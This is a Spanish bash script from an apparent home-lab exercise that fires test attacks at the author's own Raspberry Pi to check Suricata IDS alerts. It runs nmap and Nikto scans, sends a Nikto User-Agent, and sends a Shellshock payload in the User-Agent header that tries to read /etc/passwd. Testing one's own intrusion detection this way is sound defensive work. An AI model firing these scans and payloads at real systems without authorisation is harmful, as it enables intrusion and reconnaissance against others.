#!/usr/bin/env bash
# Ataques para probar el IDS (fase 10). Se ejecuta desde kali-atacante.
#   ./ataque-ids.sh 192.168.1.121
#
# Apunta a servicios REALES de la Pi (puertos 22/53/80/443), no a los señuelos,
# para que el protagonista sea Suricata y no el honeypot. Solo contra tu propia
# Raspberry: atacar sistemas ajenos es delito (art. 197 bis CP).
set -u
T="${1:?Uso: $0 <IP de la Raspberry>}"
titulo(){ printf '\n\033[1;35m[%s] %s\033[0m\n' "$(date +%T)" "$*"; }

for c in nmap curl; do command -v "$c" >/dev/null || { echo "Falta $c"; exit 1; }; done

titulo "1 · Escaneo con detección de versiones (nmap -sV) sobre servicios reales"
nmap -Pn -sV -T4 -p 22,53,80,443 "$T"

titulo "2 · Intento de Shellshock en la cabecera User-Agent (puerto 80)"
curl -s -m 8 -A "() { :;}; echo; /bin/cat /etc/passwd" "http://$T/" -o /dev/null && echo "enviado"

titulo "3 · User-Agent de herramienta ofensiva (dispara reglas de política)"
curl -s -m 8 -A "Nikto/2.5" "http://$T/" -o /dev/null && echo "enviado"

titulo "4 · Escaneo de vulnerabilidades web con Nikto (si está instalado)"
if command -v nikto >/dev/null; then
  nikto -host "http://$T" -maxtime 60s 2>/dev/null | tail -n 15
else
  echo "nikto no instalado — instálalo con: sudo apt install -y nikto"
fi

titulo "Hecho. Mira las alertas en Grafana (IDS · Suricata) o en la Raspberry:"
echo "  sudo tail -n300 /var/log/suricata/eve.json | jq -r 'select(.event_type==\"alert\") | .alert.signature' | sort | uniq -c | sort -rn"
